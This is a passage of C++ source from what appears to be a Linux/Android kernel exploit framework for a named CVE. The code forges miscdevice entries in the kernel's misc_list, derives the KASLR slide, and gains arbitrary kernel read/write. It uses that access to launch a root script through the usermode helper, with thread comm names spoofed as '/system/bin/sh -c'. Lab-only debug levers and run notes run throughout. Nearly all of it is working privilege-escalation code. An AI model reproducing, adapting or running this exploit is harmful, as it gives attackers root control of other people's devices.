            }

            /* The real root script is written by write_root_script() at
             * setup; its $0.conf sidecar carries LOG/TARGETS. The pty wrapper
             * exports PATH (the helper envp is empty) and execs the script with
             * its path as $0 so that sidecar resolves. */
            const std::string &root_script =
                    config::runtime_config_snapshot().root_script_path;
            if (root_script.empty()) {
                pr_warning("umh stage: runtime has no root-script path\n");
                return StageResult::Failed;
            }
            {
                support::UniqueFd check(
                        open(root_script.c_str(), O_RDONLY | O_CLOEXEC));
                if (!check.valid()) {
                    pr_warning("umh stage: root script unreadable path=%s errno=%d\n",
                               root_script.c_str(), errno);
                    return StageResult::Failed;
                }
            }
            const std::string marker = session.runtime.home_dir + "/.umh-stage-ok";
            unlink(marker.c_str());

            /* The pty must exist before thread C's comm can name it. */
            support::UniqueFd master;
            char dot[32] = {};
            if (!lab_insert_only) {
                master.reset(open("/dev/ptmx", O_RDWR | O_NOCTTY | O_CLOEXEC));
                if (!master.valid()) {
                    pr_warning("umh stage: /dev/ptmx failed errno=%d\n", errno);
                    return StageResult::Failed;
                }
                int32_t unlock = 0;
                ioctl(master.get(), TIOCSPTLCK, &unlock);
                int32_t ptn = 0;
                ioctl(master.get(), TIOCGPTN, &ptn);
                char pts[32] = {};
                snprintf(pts, sizeof(pts), "/dev/pts/%d", ptn);
                snprintf(dot, sizeof(dot), ". %s", pts);
                if (strlen(dot) >= 16) {
                    pr_warning("umh stage: comm string '%s' exceeds TASK_COMM_LEN\n",
                               dot);
                    return StageResult::Failed;
                }

                const std::string script =
                        umh_handoff::pty_wrapper(root_script, marker);
                if (write(master.get(), script.data(), script.size()) !=
                    static_cast<ssize_t>(script.size())) {
                    pr_warning("umh stage: pty script write failed errno=%d\n", errno);
                    return StageResult::Failed;
                }
            }

            /* Three comm carriers. Each finds its own task through perf; the
             * strings are the helper's path/argv (TASK_COMM_LEN 16). */
            UmhCommTask comm_a;
            UmhCommTask comm_b;
            UmhCommTask comm_c;
            attack::PerfProbe probe_a{};
            const auto comm_body = [](UmhCommTask *slot, const char *name,
                                      attack::PerfProbe *probe) {
                prctl(PR_SET_NAME, name, 0, 0, 0);
                attack::PerfProbe result = attack::perf_probe();
                slot->task.store(result.task, std::memory_order_relaxed);
                if (probe != nullptr) *probe = result;
                slot->done.store(1, std::memory_order_release);
                while (!slot->stop.load(std::memory_order_acquire)) usleep(20000);
            };
            std::thread ta;
            std::thread tb;
            std::thread tc;
            const auto stop_threads = [&]() {
                comm_a.stop.store(true);
                comm_b.stop.store(true);
                comm_c.stop.store(true);
                if (ta.joinable()) ta.join();
                if (tb.joinable()) tb.join();
                if (tc.joinable()) tc.join();
            };
            if (!lab_insert_only) {
                ta = std::thread(comm_body, &comm_a, "/system/bin/sh", &probe_a);
                for (int32_t i = 0;
                     i < comm_wait_iters &&
                     comm_a.done.load(std::memory_order_acquire) == 0;
                     i++) {
                    usleep(20000);
                }
                if (comm_a.task.load(std::memory_order_relaxed) == 0) {
                    pr_warning(
                            "umh stage: perf could not find the /system/bin/sh task\n");
                    comm_a.stop.store(true);
                    if (ta.joinable()) ta.join();
                    return StageResult::Failed;
                }
                tb = std::thread(comm_body, &comm_b, "-c", nullptr);
                tc = std::thread(comm_body, &comm_c, dot, nullptr);
                for (int32_t i = 0; i < comm_wait_iters; i++) {
                    if (comm_b.done.load(std::memory_order_acquire) != 0 &&
                        comm_c.done.load(std::memory_order_acquire) != 0) {
                        break;
                    }
                    usleep(20000);
                }
                if (comm_b.task.load(std::memory_order_relaxed) == 0 ||
                    comm_c.task.load(std::memory_order_relaxed) == 0) {
                    pr_warning("umh stage: perf could not find a comm task\n");
                    stop_threads();
                    return StageResult::Failed;
                }
            }

            uintptr_t slide = 0;
            if (!lab_insert_only) {
                if (session.addresses.has_runtime_slide()) {
                    /* The pre-W1 trace leak recovered the full x23 (including
                     * the low-21 physical misalignment the perf vote masks
                     * away). Keep the perf probe's vote as a 2 MB-page
                     * cross-check when samples are available; the probe
                     * itself still finds the comm tasks above. */
                    slide = session.addresses.runtime_text_slide();
                    uintptr_t perf_slide = 0;
                    if (umh_derive_slide(
                                umh, probe_a, link_base,
                                slide & static_cast<uintptr_t>(0x1fffffU),
                                &perf_slide) &&
                        (perf_slide & static_cast<uintptr_t>(~0x1fffffU)) !=
                                (slide & static_cast<uintptr_t>(~0x1fffffU))) {
                        pr_warning("umh stage: trace slide 0x%zx disagrees with "
                                   "the perf vote 0x%zx\n",
                                   static_cast<size_t>(slide),
                                   static_cast<size_t>(perf_slide));
                        stop_threads();
                        return StageResult::Failed;
                    }
                } else if (!umh_derive_slide(umh, probe_a, link_base, 0, &slide)) {
                    stop_threads();
                    return StageResult::Failed;
                }
            }
            uintptr_t text_base = link_base + slide;
            /* Lab lever (2026-12-04): on this 6.6.66 image the perf vote lands
             * one 2 MiB slot below _text on both sampled boots (voted base
             * 0x...6200000 / 0x...0c00000 vs the true 0x...6400000 /
             * 0x...0e00000: every profile symbol offset says so), so every
             * profile text pointer is 2 MiB off and the first fops call traps
             * KCFI (measured at vfs_write + f_op->write). With the lab root and
             * kptr_restrict=0 the true base can be recovered from kallsyms:
             * simple_attr_write's runtime address minus the profile's offset.
             * Env-gated -- the product cannot read kallsyms. */
            if (const char *v = getenv("GHOSTLOCK_LAB_SLIDE_FROM_KALLSYMS")) {
                if (v[0] == '1' && umh.carrier.simple_attr_write.has_value() &&
                    umh.carrier.simple_attr_write.value() != 0) {
                    FILE *ksym = fopen("/proc/kallsyms", "re");
                    if (ksym != nullptr) {
                        char line[256];
                        unsigned long long addr = 0;
                        char type = 0;
                        char name[160];
                        while (fgets(line, sizeof(line), ksym) != nullptr) {
                            if (sscanf(line, "%llx %c %159s", &addr, &type, name) == 3 &&
                                strcmp(name, "simple_attr_write") == 0) {
                                const uintptr_t cand =
                                        static_cast<uintptr_t>(addr) -
                                        static_cast<uintptr_t>(
                                                umh.carrier.simple_attr_write.value());
                                if (addr != 0 && (cand & 0x1fffffULL) == 0) {
                                    pr_info("lab: kallsyms text_base=0x%zx "
                                            "(slide base=0x%zx)\n",
                                            static_cast<size_t>(cand),
                                            static_cast<size_t>(text_base));
                                    text_base = cand;
                                }
                                break;
                            }
                        }
                        fclose(ksym);
                    }
                }
            }
            const uintptr_t comm_off = profile::task_comm_off();
            uintptr_t path = 0;
            uintptr_t arg0 = 0;
            uintptr_t arg1 = 0;
            uintptr_t arg2 = 0;
            if (lab_insert_only) {
                pr_warning("lab: umh insert-only; comm/slide skipped, text_base="
                           "link base\n");
                path = kernel::INIT_TASK + comm_off;
                arg0 = path;
                arg1 = path;
                arg2 = path;
            } else {
                path = comm_a.task.load() + comm_off;
                arg0 = path;
                arg1 = comm_b.task.load() + comm_off;
                arg2 = comm_c.task.load() + comm_off;
            }

            /* Host choice: binder's trigger is a plain open/close (no seccomp
             * risk); key_gc is the clean-tail host but its syscalls may be
             * filtered and a SIGSYS would kill the run. The plan's diagnostic
             * can promote key_gc once the filter is known. */
            const profile::UmhHostFacts *host = nullptr;
            const char *host_name = "";
            if (umh.binder.symbol.has_value() && umh.binder.symbol.value() != 0) {
                host = &umh.binder;
                host_name = "binder";
            } else if (umh.key_gc.symbol.has_value() &&
                       umh.key_gc.symbol.value() != 0) {
                host = &umh.key_gc;
                host_name = "key_gc";
            }
            if (host == nullptr) {
                pr_warning("umh stage: no usable host in the profile\n");
                stop_threads();
                return StageResult::Failed;
            }
            const uint64_t host_off = required(host->symbol);
            pr_info("umh stage: host=%s text_base=0x%016zx path=0x%016zx\n", host_name,
                    text_base, path);

            /* --- the page carrier: miscdevice/simple_attr -------------------
             * The text `work.func` cannot be stored by the page-free route
             * (plan §9). One prepared payload page holds controller C and data
             * D; one page-free Value write puts C at the head of misc_list;
             * two fds then store (and read) arbitrary kernel words with no
             * collateral. The list is unlinked, walked back to its true head,
             * relinked, and restored exactly. */
            const profile::UmhCarrierFacts &cf = umh.carrier;
            const uintptr_t misc_target = data_alias(required(cf.misc_list));
            const uintptr_t misc_va = text_base + required(cf.misc_list);
            const uintptr_t uinput_list =
                    text_base + required(cf.uinput_misc) + required(cf.miscdevice_list);
            if (misc_target == 0) {
                pr_warning("umh stage: misc_list alias unresolved\n");
                stop_threads();
                return StageResult::Failed;
            }
            /* The delivery probe's channel and its end state (plan §3.3): the
             * entry's data field is the write target; every path leaves it at
             * the W1 scratch word (`alias(scratch) + 0x100`, the value W1's own
             * write carries). */
            const uintptr_t delivery_target =
                    data_alias(required(umh.delivery.entry_data));
            const uintptr_t scratch_value = data_alias(*scratch) + 0x100;
            if (delivery_target == 0 || scratch_value == 0x100 ||
                required(umh.delivery.entry_data) == 0) {
                pr_warning("umh stage: delivery probe channel unresolved\n");
                stop_threads();
                return StageResult::Failed;
            }
            /* The probe must not read or write the candidate page, so it can
             * only run on the page-free route (the profile's anchor + W1
             * scratch). Without it attack_write would spray or reuse a page,
             * which is the unsafe shape the probe exists to replace. */
            if (!support::page_free_run()) {
                pr_error("umh stage: the delivery probe needs the page-free "
                         "route (reason=%s); refusing the stage\n",
                         support::page_free_reason());
                stop_threads();
                return StageResult::Failed;
            }
            support::CarrierPagePlan plan{};
            plan.active = true;
            plan.minor = carrier_minor;
            plan.second_minor = carrier_minor2;
            /* Lab diagnostic (2026-12-03): give the fake miscdevices minors
             * that match no real node, so ambient system opens of
             * /dev/ashmem (127) / /dev/uinput (223) walk past them. Isolates
             * whether a landed insert's device panic is an ambient misc_open
             * binding the fake fops. */
            if (const char *v = getenv("GHOSTLOCK_LAB_FAKE_MINOR")) {
                const int n = atoi(v);
                if (n > 0 && n < 1 << 20) plan.minor = static_cast<uint32_t>(n);
            }
            if (const char *v = getenv("GHOSTLOCK_LAB_FAKE_SECOND_MINOR")) {
                const int n = atoi(v);
                if (n > 0 && n < 1 << 20) plan.second_minor = static_cast<uint32_t>(n);
            }
            plan.set = text_base + required(cf.debugfs_u64_set);
            plan.get = text_base + required(cf.debugfs_u64_get);
            plan.write = text_base + required(cf.simple_attr_write);
            plan.read = text_base + required(cf.simple_attr_read);
            plan.llseek = text_base + required(cf.default_llseek);
            plan.uinput_list = uinput_list;
            plan.misc_list = misc_va;
            plan.miscdevice_minor = required(cf.miscdevice_minor);
            plan.miscdevice_fops = required(cf.miscdevice_fops);
            plan.miscdevice_list = required(cf.miscdevice_list);
            plan.simple_attr_set = required(cf.simple_attr_set);
            plan.simple_attr_data = required(cf.simple_attr_data);
            plan.simple_attr_fmt = required(cf.simple_attr_fmt);
            plan.simple_attr_mutex = required(cf.simple_attr_mutex);
            plan.fops_owner = required(cf.fops_owner);
            plan.fops_llseek = required(cf.fops_llseek);
            plan.fops_read = required(cf.fops_read);
            plan.fops_write = required(cf.fops_write);
            pr_info("umh stage: carrier node=%s minor=%u second=%s minor=%u "
                    "misc=0x%zx uinput=0x%zx\n",
                    carrier_path, carrier_minor, carrier_path2, carrier_minor2,
                    misc_target, uinput_list);

            /* The pre-spray route probe (a page-free parked write to the same
             * head.prev word) completed on every attempt it reached (runs
             * 50/52/56/57: pulse ok, `pselect returned` at +30 ms, clean route,
             * parked) and was removed once it had proved the fork+park
             * machinery sound; it only added a parked child and its PI residue
             * before the insert. */

            /* Lab lever: the post-route disarms are a second PI walk over the
             * just-reused stack frame. GHOSTLOCK_LAB_SKIP_DISARM=1 skips both
             * for this fork only (the earlier W1 route keeps its disarm, whose
             * ghost would otherwise poison the page spray). Diagnostic; never
             * set by the product. */
            const bool lab_skip_disarm = [] {
                const char *v = getenv("GHOSTLOCK_LAB_SKIP_DISARM");
                return v != nullptr && v[0] == '1';
            }();
            if (lab_skip_disarm) {
                pr_warning("lab: insert disarms skipped "
                           "(GHOSTLOCK_LAB_SKIP_DISARM=1)\n");
            }

            /* The insert is the one page-coupled step, and the route's `clean`
             * does not say whether the write landed. Bring the carrier up,
             * prove it with a read oracle before any host write, and retry the
             * page lottery only when the evidence says the insert missed. A
             * passed oracle forbids any further insert (a second one would
             * double-link the list). The oracle writes a marker into the
             * anchor scratch (the argv0 slot, which the host overwrites later)
             * and reads it back through the carrier: a real device cannot fake
             * it, and it does not depend on SELinux state, which a lab guest
             * may skip.
             *
             * The insert runs in a forked child that parks: the child's fresh
             * mm keeps its futex state clean (an in-process second route reuses
             * W1's stale waiter and freezes at the requeue), and the parked
             * child keeps the stamped waiter's kernel stack alive after the
             * route -- the reference driver's shape. */
            const uintptr_t oracle_target = argv_alias;
            constexpr uintptr_t kOracleMarker = 0x9e3779b97f4a7c15ULL;
            int32_t carrier_attempts = 3;
            /* Lab lever: the page-delivery rate is the quantity under
             * measurement and 3 attempts cannot see it. Bounded; never set by
             * the product. */
            if (const char *v = getenv("GHOSTLOCK_LAB_CARRIER_ATTEMPTS")) {
                const int requested = atoi(v);
                if (requested > 0 && requested <= 64) {
                    carrier_attempts = requested;
                }
            }
            support::UniqueFd fd_c;
            support::UniqueFd fd_d;
            uintptr_t page_base = 0;
            int32_t fdc = -1;
            int32_t fdd = -1;
            bool carrier_ready = false;
            /* On 5.10 the forged file_operations table starts at page+0x820;
             * its `release` member is at +0x80 = C, the same word as C.minor
             * and C.get. After the get-enable write C.get holds
             * debugfs_u64_get; closing fd_c/fd_d would invoke it as ->release
             * and trip kCFI (measured: panic after handoff complete). Clear the
             * word through the carrier before the fds close. */
            bool carrier_release_armed = false;
            const auto clear_carrier_release = [&]() {
                if (!carrier_release_armed || fdc < 0 || fdd < 0) return;
                if (carrier_write(fdc, fdd, page_base + support::kCarrierCOff, 0)) {
                    carrier_release_armed = false;
                }
            };
            const auto clear_carrier_release_on_exit =
                    support::make_scope_exit([&]() noexcept { clear_carrier_release(); });
            (void) clear_carrier_release_on_exit;
            /* Pre-open oracle: /proc/misc's head is the real list's first
             * minor until our insert puts C there. Readable only while
             * permissive (i.e. after W1); when the read fails, fall back to
             * the get-enable discriminator below. */
            int32_t baseline_head = -1;
            const bool head_gate_useful =
                    carrier_head_minor(&baseline_head) &&
                    baseline_head != static_cast<int32_t>(plan.minor);
            if (!head_gate_useful) {
                pr_info("umh stage: /proc/misc gate unavailable (head=%d)\n",
                        baseline_head);
            }
            /* Lab lever (2026-12-03): park after a chosen carrier step with
             * every fd and the reclaim sockets held, so a panic inside the next
             * step is distinguishable from the dangling-misc_list crash that a
             * normal return/process exit causes after a landed insert.
             * GHOSTLOCK_LAB_STOP_AT=postroute|head|open|get|oracle. */
            const char *lab_trace_env = getenv("GHOSTLOCK_LAB_CARRIER_TRACE");
            const bool lab_trace = lab_trace_env != nullptr && lab_trace_env[0] == '1';
            auto lab_stop_here = [](const char *step) {
                const char *v = getenv("GHOSTLOCK_LAB_STOP_AT");
                if (v == nullptr || strcmp(v, step) != 0) return;
                pr_info("lab: stop at %s, parking\n", step);
                fflush(stdout);
                for (;;) pause();
            };
            for (int32_t attempt = 1;
                 attempt <= carrier_attempts && !carrier_ready; attempt++) {
                attack::slab_drain();
                plan.probe_off = support::kDeliveryProbeOff;
                plan.probe_sentinel = delivery_sentinel();
                support::arm_carrier_page(plan);
                const memory::WriteRequest page_request =
                        memory::WriteRequest::make_value(misc_target, 1);
                const uintptr_t prepared =
                        support::prepare_good_kernel_page(page_request);
                support::disarm_carrier_page();
                if (prepared == 0) {
                    pr_warning("umh stage: carrier page preparation failed "
                               "(attempt %d/%d)\n", attempt, carrier_attempts);
                    support::discard_prebuilt_page();
                    continue;
                }
                session.heap.current.base = prepared;
                /* Lab lever (2026-12-03): dump the trace buffer right after the
                 * delivery groom and before the insert route, so a panic inside
                 * the insert cannot take the groom evidence with it (the trace
                 * buffer dies with the guest). */
                if (const char *dump = getenv("GHOSTLOCK_LAB_TRACE_DUMP")) {
                    const int in_fd = open("/sys/kernel/tracing/trace", O_RDONLY);
                    if (in_fd >= 0) {
                        const int out_fd =
                                open(dump, O_WRONLY | O_CREAT | O_TRUNC, 0644);
                        if (out_fd >= 0) {
                            char buf[65536];
                            ssize_t got;
                            while ((got = read(in_fd, buf, sizeof(buf))) > 0) {
                                if (write(out_fd, buf, static_cast<size_t>(got)) < 0) {
                                    break;
                                }
                            }
                            /* The guest may panic in the insert; the trace is
                             * the only evidence, so put it on disk now. */
                            fsync(out_fd);
                            close(out_fd);
                        }
                        close(in_fd);
                    }
                    pr_info("lab: groom trace dumped to %s\n", dump);
                    fflush(stdout);
                }
                if (const char *stop_env = getenv("GHOSTLOCK_LAB_STOP_AFTER_PREPARE")) {
                    if (stop_env[0] == '1') {
                        pr_info("lab: stop after prepare, parking\n");
                        fflush(stdout);
                        for (;;) pause();
                    }
                }
                /* Delivery probe (docs/analysis/kdp-delivery-oracle-plan.md
                 * §3.3): prove the reclaimed page before anything links it.
                 * The write is W1's page-free value shape carrying the
                 * candidate page; the read is one inline 32-bit load from it
                 * through the read-only poolsize entry. Every failure is a
                 * safe false negative, and a miss never reaches the insert. */
                const bool lab_skip_probe = [] {
                    const char *v = getenv("GHOSTLOCK_LAB_SKIP_DELIVERY_PROBE");
                    return v != nullptr && v[0] == '1';
                }();
                const bool lab_force_probe_miss = [] {
                    const char *v = getenv("GHOSTLOCK_LAB_FORCE_PROBE_MISS");
                    return v != nullptr && v[0] == '1';
                }();
                bool delivered = true;
                if (!lab_skip_probe) {
                    const uintptr_t saved_base = session.heap.current.base;
                    const uintptr_t saved_last_mm =
                            session.heap.current.last_mm_struct;
                    const uintptr_t saved_lock = session.heap.current.fake_lock;
                    const uintptr_t saved_w0 = session.heap.current.fake_w0;
                    const uintptr_t saved_task = session.heap.current.fake_task;
                    const uintptr_t saved_parent = session.heap.current.fake_parent;
                    const uintptr_t saved_right = session.heap.current.fake_right;
                    const uintptr_t saved_left = session.heap.current.fake_left;
                    const uintptr_t saved_fops = session.heap.current.fake_fops;
                    delivered = false;
                    if (!lab_force_probe_miss) {
                        for (int32_t probe = 1;
                             probe <= kDeliveryProbeAttempts && !delivered; probe++) {
                            const memory::WriteRequest probe_request =
                                    memory::WriteRequest::make_value(
                                            delivery_target,
                                            prepared + support::kDeliveryProbeOff);
                            /* In-process, the same shape W1 uses: its ladder runs many in-process
                             * routes per boot with fresh anchor slots. (The earlier "a parked child
                             * defers the store" reading was the kern_table channel bug: the write
                             * landed on a boot-time copy the file never reads. With the in-place
                             * poolsize entry the store is visible to the first poll.) */
                            int32_t before = 0;
                            const bool have_before = read_delivery_sysctl(&before);
                            (void) Cve2026_43499Policy::template attack_write<M>(
                                    session, probe_request, "delivery probe");
                            /* The live (in-place) entry is synchronous: the
                             * store was visible to the first poll on the
                             * diting (waited 2 ms, 2026-12-12). The bound is a
                             * safety net for a delayed store; the earlier
                             * "2 s, changed later" reading was the kern_table
                             * copy bug, not latency. */
                            int32_t seen = before;
                            int32_t waited_ms = 0;
                            constexpr long kProbePollNs = 2L * 1000L * 1000L;
                            constexpr int32_t kProbePollMs = 2;
                            for (int32_t wait = 0; wait < 1000; wait++) {
                                struct timespec tick{0, kProbePollNs};
                                (void) nanosleep(&tick, nullptr);
                                waited_ms += kProbePollMs;
                                int32_t now = 0;
                                if (!read_delivery_sysctl(&now)) break;
                                seen = now;
                                if (!have_before || now != before) break;
                            }
                            if (!have_before) {
                                pr_warning("umh stage: delivery probe read "
                                           "failed errno=%d (probe %d/%d)\n",
                                           errno, probe, kDeliveryProbeAttempts);
                                break;
                            }
                            /* The entry changed but is not the sentinel: the
                             * write landed and redirected it to a page that is
                             * not this attempt's payload (a wrong leak, a
                             * receipt miss, or the order-0 fallback). Retrying
                             * the same page cannot change that verdict, and on
                             * the 6.1 compat route each retry is another route
                             * (exposure). Retry only an unchanged read, i.e. a
                             * genuine write miss. */
                            const bool landed = static_cast<uint32_t>(seen) !=
                                                static_cast<uint32_t>(before);
                            delivered = static_cast<uint32_t>(seen) ==
                                        plan.probe_sentinel;
                            pr_info("umh stage: delivery probe waited %dms\n",
                                    waited_ms);
                            pr_info("umh stage: delivery probe %d/%d "
                                    "sentinel=0x%x seen=0x%x %s\n", probe,
                                    kDeliveryProbeAttempts,
                                    static_cast<unsigned>(plan.probe_sentinel),
                                    static_cast<unsigned>(
                                            static_cast<uint32_t>(seen)),
                                    delivered
                                            ? "delivered"
                                            : (landed ? "landed/foreign"
                                                      : "write-miss"));
                            if (landed) break;
                        }
                    } else {
                        pr_warning("umh stage: delivery probe forced miss (lab)\n");
                    }
                    /* The entry ends at the W1 scratch on every path: one
                     * page-free value write with the exact value W1 uses, so
                     * nothing reads the candidate page again. */
                    const bool lab_no_redirect = [] {
                        const char *v = getenv("GHOSTLOCK_LAB_PROBE_NO_REDIRECT");
                        return v != nullptr && v[0] == '1';
                    }();
                    if (!lab_no_redirect) {
                        const memory::WriteRequest redirect =
                                memory::WriteRequest::make_value(delivery_target,
                                                                 scratch_value);
                        (void) Cve2026_43499Policy::template attack_write<M>(
                                session, redirect, "delivery probe redirect");
                    }
                    /* The page-free writes install a page-free layout; put
                     * the prepared page's route state back for the insert. */
                    session.heap.current.base = saved_base;
                    session.heap.current.last_mm_struct = saved_last_mm;
                    session.heap.current.fake_lock = saved_lock;
                    session.heap.current.fake_w0 = saved_w0;
                    session.heap.current.fake_task = saved_task;
                    session.heap.current.fake_parent = saved_parent;
                    session.heap.current.fake_right = saved_right;
                    session.heap.current.fake_left = saved_left;
                    session.heap.current.fake_fops = saved_fops;
                    /* Lab lever (2026-12-12): park after the probe so a crash
                     * can be attributed to the probe or the insert. */
                    if (const char *probe_stop = getenv("GHOSTLOCK_LAB_PROBE_STOP")) {
                        if (probe_stop[0] == '1') {
                            pr_info("lab: probe stop delivered=%d, parking\n",
                                    delivered ? 1 : 0);
                            fflush(stdout);
                            for (;;) pause();
                        }
                    }
                    if (!delivered) {
                        pr_warning("umh stage: delivery probe: page not "
                                   "delivered (attempt %d/%d)\n", attempt,
                                   carrier_attempts);
                        support::discard_prebuilt_page();
                        continue;
                    }
                }
                support::arm_page_route();
                support::arm_prepared_page();
                const memory::WriteRequest insert_request =
                        memory::WriteRequest::make_value(misc_target, 1);
                support::lab_arm_skip_disarm(lab_skip_disarm);
                const bool inserted = Cve2026_43499Policy::template parked_write<M>(
                        session, insert_request, "umh carrier insert");
                support::lab_arm_skip_disarm(false);
                support::disarm_prepared_page();
                support::disarm_page_route();
                page_base = session.heap.current.base;
                if (lab_trace) {
                    pr_info("lab: postroute inserted=%d base=0x%zx\n",
                            inserted ? 1 : 0, static_cast<size_t>(page_base));
                    fflush(stdout);
                }
                lab_stop_here("postroute");
                if (!inserted || page_base == 0) {
                    pr_warning("umh stage: carrier insert missed "
                               "(attempt %d/%d)\n", attempt, carrier_attempts);
                    support::discard_prebuilt_page();
                    continue;
                }
                /* The parking insert stores only when the page is ours, so a
                 * head that is not C means a foreign page: retry before any
                 * carrier fd is opened. */
                if (head_gate_useful) {
                    int32_t head_now = -1;
                    const bool head_read = carrier_head_minor(&head_now);
                    if (lab_trace) {
                        pr_info("lab: head gate read=%d head=%d want=%u\n",
                                head_read ? 1 : 0, head_now, plan.minor);
                        fflush(stdout);
                    }
                    /* Lab lever (2026-12-03): stop right after the head read,
                     * before any carrier fd is opened, so a run can report
                     * whether the insert landed without exercising the carrier
                     * protocol (which faults if the page's text pointers do not
                     * carry the boot's slide, e.g. in insert-only lab mode). */
                    const char *insert_stop = getenv("GHOSTLOCK_LAB_INSERT_STOP");
                    if (insert_stop != nullptr && insert_stop[0] == '1') {
                        pr_info("lab: insert stop head=%d want=%u read=%d\n",
                                head_now, plan.minor, head_read ? 1 : 0);
                        fflush(stdout);
                        stop_threads();
                        return head_read &&
                                       head_now == static_cast<int32_t>(plan.minor)
                                   ? StageResult::Done
                                   : StageResult::Failed;
                    }
                    if (head_read && head_now != static_cast<int32_t>(plan.minor)) {
                        pr_info("umh stage: insert missed (/proc/misc head %d "
                                "!= %u; attempt %d/%d)\n", head_now,
                                plan.minor, attempt, carrier_attempts);
                        support::discard_prebuilt_page();
                        continue;
                    }
                }
                lab_stop_here("head");
                const uintptr_t c = page_base + support::kCarrierCOff;
                if (lab_trace) {
                    if (head_gate_useful && !getenv("GHOSTLOCK_LAB_INSERT_STOP"))
                        pr_info("lab: carrier trace head ok, opening fds\n");
                    else
                        pr_info("lab: carrier trace opening fds\n");
                    fflush(stdout);
                }
                fd_c.reset(open(carrier_path, O_RDWR | O_NONBLOCK | O_CLOEXEC));
                const int32_t open_c_errno = errno;
                if (lab_trace) { pr_info("lab: carrier trace open c done errno=%d\n", open_c_errno); fflush(stdout); }
                /* Promote D to the misc_list head through fd_c before opening
                 * it. C.data was filled with the write target (misc_list.next),
                 * so this single simple_attr_write -> debugfs_u64_set stores
                 * &D.list at misc_list.next: C leaves the list and the D open
                 * matches the head. This removes the carrier's dependency on
                 * the insert walk preserving C.list.next, which 6.6's PI erase
                 * does not (it relinks the inserted value with target-8) while
                 * 5.10 does. No second route and no family-specific shape. */
                if (fd_c.valid()) {
                    const uintptr_t d_promote = page_base + support::kCarrierDOff;
                    const uintptr_t d_list = d_promote + plan.miscdevice_list;
                    if (!carrier_fd_write(fd_c.get(), d_list)) {
                        pr_warning("umh stage: carrier promote failed errno=%d "
                                   "(attempt %d/%d)\n", errno, attempt,
                                   carrier_attempts);
                        fd_c.reset();
                        support::discard_prebuilt_page();
                        continue;
                    }
                    if (lab_trace) {
                        pr_info("lab: carrier trace promote misc_list.next=0x%zx\n",
                                static_cast<size_t>(d_list));
                        fflush(stdout);
                    }
                }
                fd_d.reset(open(carrier_path2, O_RDWR | O_NONBLOCK | O_CLOEXEC));
                const int32_t open_d_errno = errno;
                if (lab_trace) { pr_info("lab: carrier trace open d done errno=%d\n", open_d_errno); fflush(stdout); }
                if (!fd_c.valid() || !fd_d.valid()) {
                    pr_warning("umh stage: carrier fds failed errno=%d "
                               "(attempt %d/%d)\n", errno, attempt,
                               carrier_attempts);
                    fd_c.reset();
                    fd_d.reset();
                    support::discard_prebuilt_page();
                    continue;
                }
                fdc = fd_c.get();
                fdd = fd_d.get();
                lab_stop_here("open");
                if (lab_trace) {
                    pr_info("lab: carrier trace fds c=%d d=%d, get-enable begin\n",
                            fdc, fdd);
                    fflush(stdout);
                }
                /* Enable the read path (C.get = debugfs_u64_get). This write is
                 * also the discriminator: our simple_attr_write returns len; a
                 * real device that rejects it proves the insert missed. */
                if (!carrier_write(fdc, fdd, c, plan.get)) {
                    pr_warning("umh stage: carrier get-enable failed; insert "
                               "missed (attempt %d/%d)\n", attempt,
                               carrier_attempts);
                    /* Best effort: the file's release slot overlaps C. */
                    (void) carrier_write(fdc, fdd, c, 0);
                    fd_c.reset();
                    fd_d.reset();
                    support::discard_prebuilt_page();
                    continue;
                }
                carrier_release_armed = true;
                if (lab_trace) { pr_info("lab: carrier trace get-enable ok, oracle begin\n"); fflush(stdout); }
                lab_stop_here("get");
                uintptr_t got = 0;
                const bool engine =
                        carrier_write(fdc, fdd, oracle_target, kOracleMarker) &&
                        carrier_read(fdc, fdd, oracle_target, &got) &&
                        got == kOracleMarker;
                if (lab_trace) {
                    pr_info("lab: carrier trace oracle done got=0x%zx\n",
                            static_cast<size_t>(got));
                    fflush(stdout);
                }
                lab_stop_here("oracle");
                if (!engine) {
                    /* The get-enable write landed, so the carrier was up but
                     * the oracle disagrees. That is not provably a miss;
                     * retrying could double-link the list. Stop this run. */
                    pr_warning("umh stage: carrier oracle failed got=0x%zx; "
                               "not retrying\n", static_cast<size_t>(got));
                    clear_carrier_release();
                    fd_c.reset();
                    fd_d.reset();
                    support::discard_prebuilt_page();
                    stop_threads();
                    return StageResult::Failed;
                }
                pr_info("umh stage: carrier oracle ok attempt=%d marker=0x%zx\n",
                        attempt, static_cast<size_t>(got));
                carrier_ready = true;
            }
            if (!carrier_ready) {
                pr_warning("umh stage: carrier did not come up\n");
                stop_threads();
                return StageResult::Failed;
            }
            const uintptr_t c = page_base + support::kCarrierCOff;
            const uintptr_t d = page_base + support::kCarrierDOff;
            const uint32_t list_off = required(cf.miscdevice_list);
            pr_info("umh stage: carrier page=0x%zx C=0x%zx D=0x%zx\n", page_base, c,
                    d);

            /* Best effort if the carrier misbehaves after the insertion: point
             * the head at a real node so a freed page is not left in the list.
             * Parked like the insertion: a route write here must not tear its
             * PI race down either. */
            const auto carrier_abort = [&]() {
                const memory::WriteRequest restore =
                        memory::WriteRequest::make_value(misc_target, uinput_list);
                (void) Cve2026_43499Policy::template parked_write<M>(
                        session, restore, "umh carrier abort restore");
            };

            const auto carrier_fail = [&](const char *what) {
                pr_warning("umh stage: carrier %s failed errno=%d\n", what, errno);
                carrier_abort();
                stop_threads();
            };
            /* D.minor = 0: both forged minors are 0, so the real device that
             * owns this minor is not shadowed. */
            if (!carrier_write(fdc, fdd, d, 0)) {
                carrier_fail("D zero");
                return StageResult::Failed;
            }
            /* Unlink C: misc_list.next = &D.list. C's fd stays usable; the
             * read path has already clobbered C, and C is out of the list. */
            if (!carrier_write(fdc, fdd, misc_target, d + list_off)) {
                carrier_fail("unlink");
                return StageResult::Failed;
            }
            /* Walk prev from uinput's node to the node whose prev is the list
             * head; that node is the original head H. */
            uintptr_t head = 0;
            uintptr_t node = uinput_list;
            for (int32_t i = 0; i < 64; i++) {
                uintptr_t prev = 0;
                if (!carrier_read(fdc, fdd, node + 8, &prev)) break;
                pr_info("umh stage: carrier walk node=0x%zx prev=0x%zx\n", node,
                        prev);
                if (prev == misc_va) {
                    head = node;
                    break;
                }
                if (prev < 0xffff000000000000ULL) break;
                node = prev;
            }
            if (head == 0) {
                pr_warning("umh stage: carrier head walk failed\n");
                carrier_fail("walk");
                return StageResult::Failed;
            }
            /* D.list.next = H: the chain is whole again (C is out). */
            if (!carrier_write(fdc, fdd, d + list_off, head)) {
                carrier_fail("relink");
                return StageResult::Failed;
            }
            pr_info("umh stage: carrier head=0x%zx chain restored\n", head);

